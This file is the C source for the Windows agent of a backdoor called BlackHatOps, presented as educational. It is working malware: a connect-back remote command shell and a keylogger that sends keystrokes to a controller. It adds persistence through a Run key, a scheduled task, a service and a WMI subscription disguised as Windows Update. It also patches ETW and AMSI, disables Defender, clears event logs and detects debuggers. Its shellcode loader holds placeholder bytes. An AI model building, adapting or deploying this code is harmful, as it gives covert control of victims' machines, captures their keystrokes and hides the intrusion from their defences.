// =============================================
// BLACKHATOPS BACKDOOR - Windows agent (educational / authorized testing only)
// AUTHOR - CYBERFORGEEX (VASAN DILKSAN)
// DISCLAIMER - USE THE BACKDOOR WITH PROPER AUTHORIZATION.
//
// Protocol: see protocol.h. Each frame is [type:1][length:4 LE][payload].
// Commands are XOR-obfuscated with BHO_CMD_XOR_KEY, responses and key
// events with BHO_RSP_XOR_KEY. This is obfuscation, not security.
// =============================================

#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <winternl.h>
#include <direct.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#include "protocol.h"

/* ---- shared connection state ------------------------------------------- */

static SOCKET g_sock = INVALID_SOCKET;
static volatile LONG g_connected = 0;
static CRITICAL_SECTION g_send_lock;
static HANDLE g_keylog_thread = NULL;

/* ---- forward declarations ---------------------------------------------- */

static int send_all(SOCKET s, const void *buf, size_t len);
static int send_frame(unsigned char type, const unsigned char *payload, uint32_t len);
static int recv_all(SOCKET s, void *buf, size_t len);
static int recv_frame(SOCKET s, unsigned char *type, unsigned char **payload, uint32_t *len);
static int send_response(const char *text);
static void append_text(char *dst, size_t cap, size_t *used, const char *src);

static void PatchETW(void);
static void BypassAMSI(void);
static int CheckDebugger(void);
static void ProcessMasquerade(void);
static int AdvancedPersistence(void);
static int ExecuteEncryptedShellcode(void);
static int AtomBombingInjection(DWORD targetPid);
static void AdvancedShell(void);
static void ChainExploits(void);
static void BypassDefenses(void);
static void DisableWindowsDefender(void);
static void ClearEventLogs(void);
static void EnableGodMode(void);
static DWORD WINAPI AdvancedKeylogger(LPVOID lpParam);

/* ---- protocol helpers ---------------------------------------------------- */

static int send_all(SOCKET s, const void *buf, size_t len)
{
    const char *p = (const char *)buf;
    size_t sent = 0;

    while (sent < len) {
        int n = send(s, p + sent, (int)(len - sent), 0);
        if (n <= 0) {
            return 0;
        }
        sent += (size_t)n;
    }
    return 1;
}

static int send_frame(unsigned char type, const unsigned char *payload, uint32_t len)
{
    unsigned char header[BHO_FRAME_HEADER_SIZE];
    int ok;

    if (g_sock == INVALID_SOCKET) {
        return 0;
    }

    header[0] = type;
    bho_store_u32_le(header + 1, len);

    EnterCriticalSection(&g_send_lock);
    ok = send_all(g_sock, header, sizeof(header)) &&
         (len == 0 || send_all(g_sock, payload, len));
    LeaveCriticalSection(&g_send_lock);

    if (!ok) {
        g_connected = 0;
    }
    return ok;
}

static int recv_all(SOCKET s, void *buf, size_t len)
{
    char *p = (char *)buf;
    size_t got = 0;

    while (got < len) {
        int n = recv(s, p + got, (int)(len - got), 0);
        if (n <= 0) {
            return 0;
        }
        got += (size_t)n;
    }
    return 1;
}

static int recv_frame(SOCKET s, unsigned char *type, unsigned char **payload, uint32_t *len)
{
    unsigned char header[BHO_FRAME_HEADER_SIZE];
    uint32_t n;
    unsigned char *buf;

    if (!recv_all(s, header, sizeof(header))) {
        return 0;
    }

    n = bho_load_u32_le(header + 1);
    if (n > BHO_MAX_COMMAND) {
        return 0;
    }

    buf = (unsigned char *)malloc((size_t)n + 1);
    if (!buf) {
        return 0;
    }
    if (n > 0 && !recv_all(s, buf, n)) {
        free(buf);
        return 0;
    }
    buf[n] = '\0';

    *type = header[0];
    *payload = buf;
    *len = n;
    return 1;
}

static int send_response(const char *text)
{
    size_t len = strlen(text);
    unsigned char *buf;
    int ok;

    if (len > BHO_MAX_RESPONSE) {
        len = BHO_MAX_RESPONSE;
    }

    buf = (unsigned char *)malloc(len ? len : 1);
    if (!buf) {
        return 0;
    }
    memcpy(buf, text, len);
    bho_xor_bytes(buf, len, (unsigned char)BHO_RSP_XOR_KEY);

    ok = send_frame(BHO_FRAME_RSP, buf, (uint32_t)len);
    free(buf);
    return ok;
}

static void append_text(char *dst, size_t cap, size_t *used, const char *src)
{
    size_t n;

    if (cap == 0 || *used >= cap - 1) {
        return;
    }
    n = strlen(src);
    if (n > cap - 1 - *used) {
        n = cap - 1 - *used;
    }
    memcpy(dst + *used, src, n);
    *used += n;
    dst[*used] = '\0';
}

/* ---- evasion helpers ----------------------------------------------------- */

static void PatchETW(void)
{
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    FARPROC etwEventWrite;
    DWORD oldProtect = 0;

    if (!ntdll) {
        return;
    }
    etwEventWrite = GetProcAddress(ntdll, "EtwEventWrite");
    if (!etwEventWrite) {
        return;
    }
    if (!VirtualProtect((LPVOID)etwEventWrite, 1, PAGE_READWRITE, &oldProtect)) {
        return;
    }
    *(BYTE *)etwEventWrite = 0xC3; /* ret */
    FlushInstructionCache(GetCurrentProcess(), (LPCVOID)etwEventWrite, 1);
    VirtualProtect((LPVOID)etwEventWrite, 1, oldProtect, &oldProtect);
}

static void BypassAMSI(void)
{
    HMODULE amsi = LoadLibraryA("amsi.dll");
    FARPROC amsiScanBuffer;
    DWORD oldProtect = 0;

    if (!amsi) {
        return;
    }
    amsiScanBuffer = GetProcAddress(amsi, "AmsiScanBuffer");
    if (!amsiScanBuffer) {
        return;
    }
    if (!VirtualProtect((LPVOID)amsiScanBuffer, 4, PAGE_READWRITE, &oldProtect)) {
        return;
    }
    ((BYTE *)amsiScanBuffer)[0] = 0x31; /* xor eax, eax */
    ((BYTE *)amsiScanBuffer)[1] = 0xC0;
    ((BYTE *)amsiScanBuffer)[2] = 0xC3; /* ret */
    FlushInstructionCache(GetCurrentProcess(), (LPCVOID)amsiScanBuffer, 3);
    VirtualProtect((LPVOID)amsiScanBuffer, 4, oldProtect, &oldProtect);
}

static int CheckDebugger(void)
{
    BOOL remote = FALSE;

    if (IsDebuggerPresent()) {
        return 1;
    }
    if (CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote) && remote) {
        return 1;
    }
    return 0;
}

/* Diagnostics for connect failures: print this machine's IPv4 addresses and
 * report whether the target matches one of them (i.e. the agent is talking
 * to itself, which is the classic NAT-VM configuration mistake). */
static int ReportLocalIPv4(const char *target)
{
    char name[256];
    struct addrinfo hints;
    struct addrinfo *res = NULL;
    struct addrinfo *p;
    char buf[INET_ADDRSTRLEN];
    int matches = 0;

    if (gethostname(name, (int)sizeof(name)) != 0) {
        return 0;
    }
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(name, NULL, &hints, &res) != 0 || !res) {
        return 0;
    }

    fprintf(stderr, "    this machine's IPv4 addresses:");
    for (p = res; p; p = p->ai_next) {
        struct sockaddr_in *sin = (struct sockaddr_in *)p->ai_addr;
        if (p->ai_addr && inet_ntop(AF_INET, &sin->sin_addr, buf, sizeof(buf))) {
            fprintf(stderr, " %s", buf);
            if (strcmp(buf, target) == 0) {
                matches = 1;
            }
        }
    }
    fprintf(stderr, "\n");
    freeaddrinfo(res);
    return matches;
}

/* When the agent is started from an interactive shell the console is shared
 * with that shell: closing the window makes Windows terminate every attached
 * process, which drops the connection. Relaunch ourselves in a hidden
 * background console (CREATE_NO_WINDOW) and let the foreground copy exit, so
 * the agent survives the shell being closed. Returns 1 when the detached
 * copy was started. */
static int RelaunchDetached(const char *host, unsigned short port)
{
    char exePath[MAX_PATH];
    char cmdLine[MAX_PATH + 64];
    DWORD pathLen;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    int n;

    pathLen = GetModuleFileNameA(NULL, exePath, (DWORD)sizeof(exePath));
    if (pathLen == 0 || pathLen >= (DWORD)sizeof(exePath)) {
        return 0;
    }
    n = snprintf(cmdLine, sizeof(cmdLine), "\"%s\" \"%s\" %u",
                 exePath, host, (unsigned)port);
    if (n <= 0 || (size_t)n >= sizeof(cmdLine)) {
        return 0;
    }

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    if (!CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE, CREATE_NO_WINDOW,
                        NULL, NULL, &si, &pi)) {
        return 0;
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 1;
}

static void ProcessMasquerade(void)
{
    char fakePath[MAX_PATH];
    UINT len;

    len = GetSystemDirectoryA(fakePath, (UINT)sizeof(fakePath));
    if (len == 0 || len >= sizeof(fakePath)) {
        return;
    }
    if ((size_t)len + sizeof("\\svchost.exe") <= sizeof(fakePath)) {
        memcpy(fakePath + len, "\\svchost.exe", sizeof("\\svchost.exe"));
    }

    /* Rewriting the PEB ImagePathName is intentionally left unimplemented.
     * Resolving the path above documents the intended target without
     * mutating process structures. */
}

/* ---- persistence --------------------------------------------------------- */

static int AdvancedPersistence(void)
{
    char szPath[MAX_PATH];
    DWORD pathLen;
    char cmd[2048];
    HKEY hKey;
    SC_HANDLE scManager;
    SC_HANDLE service;
    int n;

    pathLen = GetModuleFileNameA(NULL, szPath, (DWORD)sizeof(szPath));
    if (pathLen == 0 || pathLen >= sizeof(szPath)) {
        send_response("persistence failed\n");
        return -1;
    }

    /* 1. Registry Run key (HKCU). */
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
                      "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, "WindowsUpdateService", 0, REG_SZ,
                       (const BYTE *)szPath, pathLen + 1);
        RegCloseKey(hKey);
    }

    /* 2. Scheduled task. */
    n = snprintf(cmd, sizeof(cmd),
                 "schtasks /create /tn \"MicrosoftWindowsUpdate\" /tr \"%s\" "
                 "/sc onlogon /ru SYSTEM /f >nul 2>&1",
                 szPath);
    if (n > 0 && (size_t)n < sizeof(cmd)) {
        (void)system(cmd);
    }

    /* 3. Service installation. */
    scManager = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (scManager) {
        service = CreateServiceA(
            scManager, "WindowsUpdateService", "Windows Update Service",
            SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
            SERVICE_AUTO_START, SERVICE_ERROR_NORMAL,
            szPath, NULL, NULL, NULL, NULL, NULL);
        if (service) {
            StartServiceA(service, 0, NULL);
            CloseServiceHandle(service);
        }
        CloseServiceHandle(scManager);
    }

    /* 4. WMI event subscription. */
    n = snprintf(cmd, sizeof(cmd),
        "powershell -NoProfile -Command \""
        "$Filter = Set-WmiInstance -Class __EventFilter -Namespace 'root\\\\subscription' "
        "-Arguments @{Name='WinLogonFilter'; EventNameSpace='root\\\\cimv2'; "
        "QueryLanguage='WQL'; Query='SELECT * FROM __InstanceCreationEvent WITHIN 10 "
        "WHERE TargetInstance ISA \\\"Win32_LogonSession\\\"'}; "
        "$Consumer = Set-WmiInstance -Class CommandLineEventConsumer "
        "-Namespace 'root\\\\subscription' -Arguments @{Name='WinLogonConsumer'; "
        "ExecutablePath='%s';}; "
        "Set-WmiInstance -Class __FilterToConsumerBinding "
        "-Namespace 'root\\\\subscription' -Arguments @{Filter=$Filter; Consumer=$Consumer};"
        "\" >nul 2>&1",
        szPath);
    if (n > 0 && (size_t)n < sizeof(cmd)) {
        (void)system(cmd);
    }

    send_response("persistence attempted\n");
    return 0;
}

/* ---- in-memory shellcode ------------------------------------------------- */

typedef NTSTATUS (NTAPI *pfnNtAllocateVirtualMemory)(
    HANDLE, PVOID *, ULONG_PTR, PSIZE_T, ULONG, ULONG);

static int ExecuteEncryptedShellcode(void)
{
#ifndef BHO_ENABLE_DEMO_PAYLOAD
    /* The bundled "encrypted_payload" is a 32-byte placeholder, not machine
     * code for this architecture. Running it in a thread raises an
     * unhandled exception that takes the whole agent down, which the
     * controller reports as "Connection lost". Do not execute it. Rebuild
     * with -DBHO_ENABLE_DEMO_PAYLOAD only after replacing the bytes with a
     * payload you are authorized to run. */
    return 0;
#else
    /* Demo payload only: these bytes are not a working shellcode. Replace
     * with a payload you are authorized to run. */
    static const unsigned char encrypted_payload[] = {
        0x45,0x76,0x65,0x72,0x79,0x74,0x68,0x69,0x6e,0x67,0x20,0x69,0x73,0x20,0x70,0x6f,
        0x73,0x73,0x69,0x62,0x6c,0x65,0x2c,0x20,0x74,0x68,0x65,0x20,0x69,0x6d,0x70,0x6f
    };
    static const unsigned char payload_key[] = "pliny0daykey";

    HMODULE ntdll;
    FARPROC proc;
    pfnNtAllocateVirtualMemory fnAlloc = NULL;
    LPVOID exec_mem = NULL;
    SIZE_T mem_size = sizeof(encrypted_payload);
    unsigned char *mem;
    DWORD oldProtect = 0;
    HANDLE hThread;
    DWORD waitResult;

    ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) {
        return 0;
    }
    proc = GetProcAddress(ntdll, "NtAllocateVirtualMemory");
    if (!proc) {
        return 0;
    }
    memcpy(&fnAlloc, &proc, sizeof(fnAlloc));

    /* Allocate RW, decrypt, then flip to RX before execution. */
    if (!NT_SUCCESS(fnAlloc(GetCurrentProcess(), &exec_mem, 0, &mem_size,
                           MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE))) {
        return 0;
    }

    mem = (unsigned char *)exec_mem;
    for (size_t i = 0; i < sizeof(encrypted_payload); i++) {
        mem[i] = encrypted_payload[i] ^ payload_key[i % (sizeof(payload_key) - 1)];
    }

    if (!VirtualProtect(exec_mem, mem_size, PAGE_EXECUTE_READ, &oldProtect)) {
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return 0;
    }

    hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)exec_mem, NULL, 0, NULL);
    if (!hThread) {
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return 0;
    }

    waitResult = WaitForSingleObject(hThread, 1000);
    CloseHandle(hThread);
    if (waitResult == WAIT_OBJECT_0) {
        VirtualFree(exec_mem, 0, MEM_RELEASE);
    }
    return 1;
#endif
}

/* ---- injection stub ------------------------------------------------------ */

static int AtomBombingInjection(DWORD targetPid)
{
    (void)targetPid;
    /* Not implemented: the previous version created an atom and opened the
     * process handle without performing any injection. */
    return 0;
}

/* ---- interactive shell --------------------------------------------------- */

static void AdvancedShell(void)
{
    char *response = (char *)malloc(BHO_MAX_RESPONSE);

    if (!response) {
        return;
    }

    while (g_connected) {
        unsigned char type = 0;
        unsigned char *payload = NULL;
        uint32_t len = 0;
        char *cmd;

        if (!recv_frame(g_sock, &type, &payload, &len)) {
            break;
        }
        if (type != BHO_FRAME_CMD) {
            free(payload);
            continue;
        }

        /* Controller XOR-encodes command payloads. */
        bho_xor_bytes(payload, len, (unsigned char)BHO_CMD_XOR_KEY);

        cmd = (char *)payload;

        if (strcmp(cmd, "q") == 0) {
            free(payload);
            break;
        }

        if (strncmp(cmd, "cd ", 3) == 0) {
            if (cmd[3] == '\0') {
                send_response("usage: cd <directory>\n");
            } else if (_chdir(cmd + 3) == 0) {
                send_response("ok\n");
            } else {
                send_response("cd failed\n");
            }
        } else if (strcmp(cmd, "persist") == 0) {
            AdvancedPersistence();
        } else if (strcmp(cmd, "keylog") == 0) {
            if (!g_keylog_thread) {
                g_keylog_thread = CreateThread(NULL, 0, AdvancedKeylogger, NULL, 0, NULL);
            }
            send_response(g_keylog_thread ? "keylogger started\n" : "keylogger failed\n");
        } else if (strcmp(cmd, "inject") == 0) {
            send_response(ExecuteEncryptedShellcode()
                              ? "shellcode executed\n"
                              : "no shellcode payload configured\n");
        } else if (strcmp(cmd, "exploit") == 0) {
            ChainExploits();
        } else if (strcmp(cmd, "stealth") == 0) {
            EnableGodMode();
        } else if (cmd[0] == '\0') {
            send_response("");
        } else {
            FILE *fp = _popen(cmd, "r");
            if (!fp) {
                send_response("command failed\n");
            } else {
                char chunk[1024];
                size_t used = 0;

                response[0] = '\0';
                while (fgets(chunk, sizeof(chunk), fp) != NULL) {
                    append_text(response, BHO_MAX_RESPONSE, &used, chunk);
                }
                _pclose(fp);
                send_response(response);
            }
        }

        free(payload);
    }

    free(response);
}

static void ChainExploits(void)
{
    ExecuteEncryptedShellcode();
    AtomBombingInjection(GetCurrentProcessId());
    BypassDefenses();
    send_response("exploit chain executed\n");
}

static void BypassDefenses(void)
{
    PatchETW();
    BypassAMSI();
    DisableWindowsDefender();
    ClearEventLogs();
}

static void DisableWindowsDefender(void)
{
    (void)system("powershell -NoProfile -Command "
                 "\"Set-MpPreference -DisableRealtimeMonitoring $true\" >nul 2>&1");
    (void)system("reg add "
                 "\"HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" "
                 "/v DisableAntiSpyware /t REG_DWORD /d 1 /f >nul 2>&1");
}

static void ClearEventLogs(void)
{
    (void)system("wevtutil cl System >nul 2>&1");
    (void)system("wevtutil cl Security >nul 2>&1");
    (void)system("wevtutil cl Application >nul 2>&1");
}

static void EnableGodMode(void)
{
    PatchETW();
    BypassAMSI();
    DisableWindowsDefender();
    ClearEventLogs();
    ProcessMasquerade();
    ExecuteEncryptedShellcode();
    send_response("stealth mode enabled\n");
}

/* ---- keylogger ----------------------------------------------------------- */

static DWORD WINAPI AdvancedKeylogger(LPVOID lpParam)
{
    (void)lpParam;

    while (g_connected) {
        Sleep(10);
        for (int vk = 8; vk <= 255; vk++) {
            /* 0x0001 is set once when the key transitions to pressed. */
            if (GetAsyncKeyState(vk) & 0x0001) {
                unsigned char payload =
                    (unsigned char)((unsigned char)vk ^ (unsigned char)BHO_RSP_XOR_KEY);
                if (!send_frame(BHO_FRAME_KEY, &payload, 1)) {
                    return 0;
                }
                Sleep(10);
            }
        }
        if (CheckDebugger()) {
            break;
        }
    }
    return 0;
}

/* ---- entry point --------------------------------------------------------- */

int main(int argc, char **argv)
{
    const char *host = BHO_DEFAULT_SERVER_IP;
    unsigned short port = BHO_SERVER_PORT;
    struct sockaddr_in servAddr;
    WSADATA wsaData;
    HWND console;
    int connected = 0;

    if (argc > 3) {
        fprintf(stderr, "usage: %s [host] [port]\n", argv[0]);
        return 1;
    }
    if (argc >= 2 && argv[1][0] != '\0') {
        host = argv[1];
    }
    if (argc >= 3) {
        char *end = NULL;
        unsigned long parsed = strtoul(argv[2], &end, 10);
        if (end == argv[2] || *end != '\0' || parsed == 0 || parsed > 65535) {
            fprintf(stderr, "invalid port: %s\n", argv[2]);
            return 1;
        }
        port = (unsigned short)parsed;
    }

    /* Console handling:
     *  - shared with the launching shell -> relaunch detached so closing the
     *    shell does not kill the agent;
     *  - owned by this process alone (double-click, Run key) -> hide it. */
    {
        DWORD consolePids[2];
        DWORD consoleOwners = GetConsoleProcessList(consolePids, 2);

        if (consoleOwners > 1) {
            if (RelaunchDetached(host, port)) {
                printf("[+] agent detached; running in background\n");
                return 0;
            }
        } else {
            console = GetConsoleWindow();
            if (console) {
                ShowWindow(console, SW_HIDE);
            }
        }
    }

    /* A CREATE_NO_WINDOW copy has no window to show diagnostics in; keep them
     * in %TEMP%\bho-agent.log so connection failures stay diagnosable. */
    if (GetConsoleWindow() == NULL) {
        char logPath[MAX_PATH];
        DWORD n = GetTempPathA((DWORD)sizeof(logPath), logPath);

        if (n > 0 && n < sizeof(logPath) &&
            sizeof(logPath) - n > sizeof("bho-agent.log")) {
            memcpy(logPath + n, "bho-agent.log", sizeof("bho-agent.log"));
            (void)freopen(logPath, "a", stderr);
        }
    }

    InitializeCriticalSection(&g_send_lock);

    /* ETW/AMSI patching is applied on demand through the "stealth" and
     * "exploit" commands. Doing it before connecting gets the agent
     * terminated by Defender during startup. */
    if (CheckDebugger()) {
        fprintf(stderr, "[-] debugger detected; exiting\n");
        return 1;
    }

    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        fprintf(stderr, "[-] WSAStartup failed: %d\n", WSAGetLastError());
        return 1;
    }

    memset(&servAddr, 0, sizeof(servAddr));
    servAddr.sin_family = AF_INET;
    servAddr.sin_port = htons(port);
    if (inet_pton(AF_INET, host, &servAddr.sin_addr) != 1) {
        fprintf(stderr, "invalid host: %s\n", host);
        WSACleanup();
        return 1;
    }

    {
        int lastError = 0;

        for (int attempt = 0; attempt < 5 && !connected; attempt++) {
            g_sock = socket(AF_INET, SOCK_STREAM, 0);
            if (g_sock == INVALID_SOCKET) {
                lastError = WSAGetLastError();
                break;
            }
            if (connect(g_sock, (struct sockaddr *)&servAddr, sizeof(servAddr)) == 0) {
                connected = 1;
                break;
            }
            lastError = WSAGetLastError();
            closesocket(g_sock);
            g_sock = INVALID_SOCKET;
            if (attempt < 4) {
                Sleep(5000);
            }
        }

        if (!connected) {
            fprintf(stderr, "[-] connect to %s:%u failed (WSA error %d)\n",
                    host, (unsigned)port, lastError);
            if (lastError == WSAECONNREFUSED) {
                fprintf(stderr,
                        "    connection refused: the host answered, but nothing is\n"
                        "    listening on port %u (or a firewall rejected it).\n"
                        "    Start the controller on the Linux VM (./build/server %u)\n"
                        "    and confirm %s is that VM's address, not this one's.\n",
                        (unsigned)port, (unsigned)port, host);
            }
            if (ReportLocalIPv4(host)) {
                fprintf(stderr,
                        "    WARNING: %s is one of THIS machine's own addresses -\n"
                        "    the agent is connecting to itself. Use the Linux VM's\n"
                        "    address instead (VMs on separate plain NAT networks\n"
                        "    cannot reach each other; put both on one NAT Network).\n",
                        host);
            }
            WSACleanup();
            return 1;
        }
    }

    g_connected = 1;
    AdvancedShell();

    g_connected = 0;
    if (g_sock != INVALID_SOCKET) {
        closesocket(g_sock);
        g_sock = INVALID_SOCKET;
    }
    if (g_keylog_thread) {
        CloseHandle(g_keylog_thread);
        g_keylog_thread = NULL;
    }
    WSACleanup();
    return 0;
}
